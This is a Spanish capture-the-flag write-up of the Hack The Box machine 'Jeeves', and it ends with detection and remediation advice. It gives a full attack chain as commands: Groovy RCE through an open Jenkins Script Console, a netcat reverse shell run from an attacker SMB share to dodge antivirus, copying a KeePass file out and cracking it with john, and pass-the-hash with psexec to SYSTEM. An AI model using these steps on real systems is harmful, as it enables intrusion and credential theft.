---
title: "HTB — Jeeves"
date: 2026-12-17 21:00:00 -0500
categories: [Writeups, HTB]
tags: [htb, windows, jenkins, groovy, rce, smb, keepass, john, pass-the-hash, psexec, ads, privesc]
logo: logo.png
image:
  path: banner.png
  alt: "Jeeves — Hack The Box"
description: "Un Jenkins sin autenticación en un puerto alto nos da RCE con la Script Console, una base de KeePass en Documents guarda el hash NT de Administrator, y la flag de root se esconde en un Alternate Data Stream."
---

## Resumen

| Campo | Valor |
| --- | --- |
| Plataforma | Hack The Box |
| SO | Windows 10 |
| Dificultad | Media |
| IP | `<IP_JEEVES>` |
| Técnicas | Escaneo completo de puertos · Fuzzing de directorios · Jenkins sin autenticación · Script Console (Groovy) → RCE · `nc.exe` desde un share SMB · KeePass + john · Pass-the-hash · Alternate Data Streams |

Jeeves tiene una web en el puerto 80 que imita al antiguo buscador *Ask Jeeves*, pero es un señuelo: el formulario solo lleva a una página de error estática. Lo interesante está en el **puerto 50000**, un Jetty donde, tras fuzzear directorios, aparece `/askjeeves`: un **Jenkins 2.87 sin autenticación**. Cualquiera puede entrar en *Manage Jenkins* y usar la **Script Console**, que ejecuta Groovy en el servidor. Eso es RCE directo como `kohsuke`.

En `Documents` de `kohsuke` hay una base de datos de KeePass, `CEH.kdbx`. La contraseña maestra cae con `keepass2john` + rockyou, y una de las entradas, *Backup stuff*, no guarda una contraseña sino un **hash NTLM**: el de `Administrator`. Con pass-the-hash entramos como `SYSTEM`. La última trampa es que la flag de root no está en el escritorio: está escondida en un **Alternate Data Stream** de `hm.txt`.

> [!note] Cadena de ataque
> nmap → 80 (IIS, señuelo), 135, 445, 50000 (Jetty) → feroxbuster en :50000 → `/askjeeves` → Jenkins 2.87 sin autenticación → Script Console (Groovy) → RCE como `kohsuke` → `nc.exe` servido desde un share SMB → shell (user) → `CEH.kdbx` → keepass2john + john → entrada *Backup stuff* = hash NT de `Administrator` → `nxc --local-auth -H` → `impacket-psexec` → `nt authority\system` → `dir /R` → flag en el ADS `hm.txt:root.txt`.

## Reconocimiento

```bash
sudo nmap -p- --min-rate 5000 -sS -Pn -n -oN all-ports.txt <IP_JEEVES>
```

El primer escaneo completo solo devolvió **80, 135 y 445**; el 50000 salía como `filtered`. No era cosa de la velocidad del escaneo: el servicio de ese puerto (Jetty) todavía no había arrancado. Tras **resetear la máquina**, el 50000 aparece abierto:

```bash
nmap -sCV -Pn -p80,135,445,50000 -oN services.txt <IP_JEEVES>
```

| Puerto | Servicio | Notas |
| --- | --- | --- |
| 80/tcp | HTTP | Microsoft IIS 10.0, título *Ask Jeeves* |
| 135/tcp | MSRPC | |
| 445/tcp | SMB | Sin sesión nula útil |
| 50000/tcp | HTTP | Jetty 9.4.z-SNAPSHOT, devuelve 404 en `/` |

> [!tip] Si la máquina parece tener poco, sospecha
> Un Windows con solo IIS y SMB y ninguna pista suele significar que falta algo. Repetir el `-p-` (más lento, sin `--min-rate` agresivo) o resetear la máquina antes de perder una hora en el puerto 80.

## Enumeración

### Puerto 80: el señuelo

La página de IIS es un buscador. Cualquier búsqueda lleva a `error.html`, que solo muestra una imagen de un error de SQL Server. Es estático: no hay parámetro que inyectar ni petición al backend. Se deja de lado.

### Puerto 50000: Jetty

La raíz da 404, así que toca fuzzear. Con una lista pequeña no salía nada; con la *medium* de DirBuster sí:

```bash
feroxbuster -u http://<IP_JEEVES>:50000 \
  -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt
```

Resultado: **`/askjeeves`**, un **Jenkins 2.87**. No pide login, y el menú lateral incluye *Manage Jenkins*.

## Acceso inicial: Jenkins Script Console

En *Manage Jenkins → Script Console* Jenkins ejecuta Groovy con los permisos del servicio. Primero una prueba:

```groovy
println "whoami".execute().text
```

```text
jeeves\kohsuke
```

RCE confirmada. Para la shell, la máquina tiene antivirus, así que en vez de subir `nc.exe` al disco lo ejecutamos directamente desde un share SMB nuestro.

**1. Share con `nc.exe`** en la máquina atacante:

```bash
mkdir ~/smb && cp /usr/share/windows-resources/binaries/nc.exe ~/smb/
impacket-smbserver share ~/smb -smb2support
```

**2. Listener:**

```bash
nc -lvnp 4444
```

**3. En la Script Console** (en Groovy las barras invertidas se escapan):

```groovy
"\\\\<IP_ATACANTE>\\share\\nc.exe -e cmd.exe <IP_ATACANTE> 4444".execute()
```

Llega la shell como `jeeves\kohsuke`. La flag de user está en `C:\Users\kohsuke\Desktop`.

## Escalada de privilegios

### KeePass en Documents

```cmd
dir C:\Users\kohsuke\Documents
```

Ahí está **`CEH.kdbx`**. Lo copiamos al mismo share SMB que ya tenemos levantado:

```cmd
copy C:\Users\kohsuke\Documents\CEH.kdbx \\<IP_ATACANTE>\share\
```

### Crackear la contraseña maestra

```bash
keepass2john CEH.kdbx > ceh.hash
john ceh.hash --wordlist=/usr/share/wordlists/rockyou.txt
```

John encuentra la maestra (`<PASS_KEEPASS>`) en segundos.

### Leer la base

En la Pwnbox no había `kpcli` ni KeePassXC, así que la leímos con **pykeepass** en Python:

```python
from pykeepass import PyKeePass

kp = PyKeePass('CEH.kdbx', password='<PASS_KEEPASS>')
for e in kp.entries:
    print(e.title, '|', e.username, '|', e.password)
```

Hay varias entradas, pero la que importa es **Backup stuff**: su campo de contraseña no es una contraseña, sino un hash con el formato `LM:NT`: `aad3b435b51404eeaad3b435b51404ee:<NT_HASH_ADMIN>`.

`aad3b435...` es el hash LM vacío, así que la segunda mitad es un hash NT. Lo probamos contra la cuenta local `Administrator`:

```bash
nxc smb <IP_JEEVES> -u Administrator -H <NT_HASH_ADMIN> --local-auth
```

`(Pwn3d!)`: es el hash de Administrator y tiene permisos de administración.

### Pass-the-hash con psexec

```bash
impacket-psexec Administrator@<IP_JEEVES> -hashes aad3b435b51404eeaad3b435b51404ee:<NT_HASH_ADMIN>
```

```text
C:\Windows\system32> whoami
nt authority\system
```

### La flag escondida: Alternate Data Streams

En el escritorio de `Administrator` no está `root.txt`, solo `hm.txt`, que dice que la flag está en otro sitio y que hay que mirar más a fondo. `dir` normal no enseña nada raro, pero con `/R` aparecen los **Alternate Data Streams** (ADS) de NTFS:

```cmd
dir /R C:\Users\Administrator\Desktop
```

```text
hm.txt
           hm.txt:root.txt:$DATA
```

`type` no acepta la sintaxis `archivo:stream` y falla, pero `more` leyendo desde la redirección sí funciona:

```cmd
more < hm.txt:root.txt
```

En PowerShell, lo equivalente es:

```powershell
Get-Content .\hm.txt -Stream root.txt
```

## Limpieza

- En la máquina objetivo no se escribió nada: `nc.exe` se ejecutó desde nuestro share y `CEH.kdbx` solo se copió hacia fuera. `impacket-psexec` sube un ejecutable de servicio con nombre aleatorio y lo borra al salir; si la sesión se corta, revisar `C:\Windows` y los servicios por si queda alguno.
- En Jenkins: la Script Console no deja rastro persistente, pero en un pentest real conviene avisar de que las ejecuciones pueden aparecer en los logs del servicio.
- En la máquina atacante: borrar `CEH.kdbx`, `ceh.hash`, el pot de john y la carpeta `~/smb`; parar `impacket-smbserver`.

## Lecciones aprendidas

- **Si el escaneo da poco, repetirlo o resetear.** Un servicio que no ha arrancado aparece como `filtered`; un `-p-` con `--min-rate` agresivo también puede perder puertos.
- **No quedarse en el puerto 80 si parece estático.** Un formulario que siempre lleva al mismo `error.html` es un señuelo.
- **Fuzzear con la lista adecuada.** Una raíz con 404 no es un servicio vacío; aquí hizo falta la lista *medium*.
- **Jenkins accesible sin login = RCE.** Script Console (Groovy), o un job con un paso *Execute Windows batch command*.
- **Con antivirus, ejecutar desde un share SMB** (`\\IP\share\nc.exe`) en lugar de copiar al disco.
- **Los gestores de contraseñas guardan más que contraseñas.** Un hash `LM:NT` en KeePass se usa directamente con pass-the-hash; no hace falta crackearlo.
- **`--local-auth`** en `nxc` para probar cuentas locales en una máquina que no está en un dominio.
- **ADS:** `dir /R` para verlos, `more < archivo:stream` o `Get-Content -Stream` para leerlos; `type` no sirve.

## Cadena de ataque

```text
nmap -p- → 80, 135, 445 (50000 filtered: Jetty sin arrancar) → reset → 50000 open
  → 80: IIS "Ask Jeeves" → error.html estático (señuelo)
  → feroxbuster :50000 (DirBuster medium) → /askjeeves → Jenkins 2.87 sin autenticación
  → Manage Jenkins → Script Console → "whoami".execute().text → jeeves\kohsuke
  → impacket-smbserver share ~/smb (nc.exe) + nc -lvnp 4444
  → "\\\\<IP_ATACANTE>\\share\\nc.exe -e cmd.exe <IP_ATACANTE> 4444".execute() → shell (user)
  → C:\Users\kohsuke\Documents\CEH.kdbx → copy al share
  → keepass2john + john rockyou → <PASS_KEEPASS> → pykeepass
  → entrada "Backup stuff" = aad3b435...:<NT_HASH_ADMIN>
  → nxc smb --local-auth -H → Pwn3d! → impacket-psexec -hashes → nt authority\system
  → dir /R → hm.txt:root.txt:$DATA → more < hm.txt:root.txt
```

## Visión defensiva

- **Detección:** procesos hijos de `java.exe` (el servicio de Jenkins) como `cmd.exe`, `powershell.exe` o binarios ejecutados desde rutas UNC; conexiones SMB salientes hacia IP externas o desconocidas; uso de la Script Console en los logs de Jenkins; inicios de sesión de red (4624, tipo 3) con NTLM de la cuenta local `Administrator` seguidos de la creación de un servicio (7045), el patrón típico de psexec.
- **Mitigación:** activar la seguridad de Jenkins (autenticación y autorización por matriz o por roles) y restringir *Overall/Administer*; no exponer Jenkins fuera de la red interna; ejecutar el servicio con una cuenta con privilegios mínimos; no guardar hashes ni credenciales de administración en bases de KeePass de usuarios normales, y usar maestras robustas; LAPS para que la contraseña del administrador local sea única y rote; bloquear SMB saliente.

## Remediación

| Hallazgo | Riesgo | Recomendación |
| --- | --- | --- |
| Jenkins 2.87 accesible sin autenticación, con Script Console | Crítico | Activar autenticación y autorización; restringir la Script Console a administradores; actualizar Jenkins |
| Jenkins expuesto en un puerto alto sin control de acceso | Alto | Limitar el acceso por firewall a la red de administración |
| Base de KeePass con contraseña maestra débil | Alto | Maestra larga y única; proteger también con archivo de clave |
| Hash NTLM de `Administrator` guardado en la base de un usuario | Crítico | No almacenar credenciales de administración en bóvedas personales; rotar la contraseña del administrador local (LAPS) |
| Cuenta local `Administrator` usable por red con NTLM | Alto | LAPS; restringir el inicio de sesión de red de cuentas locales (`LocalAccountTokenFilterPolicy`, GPO *Deny access from the network*) |
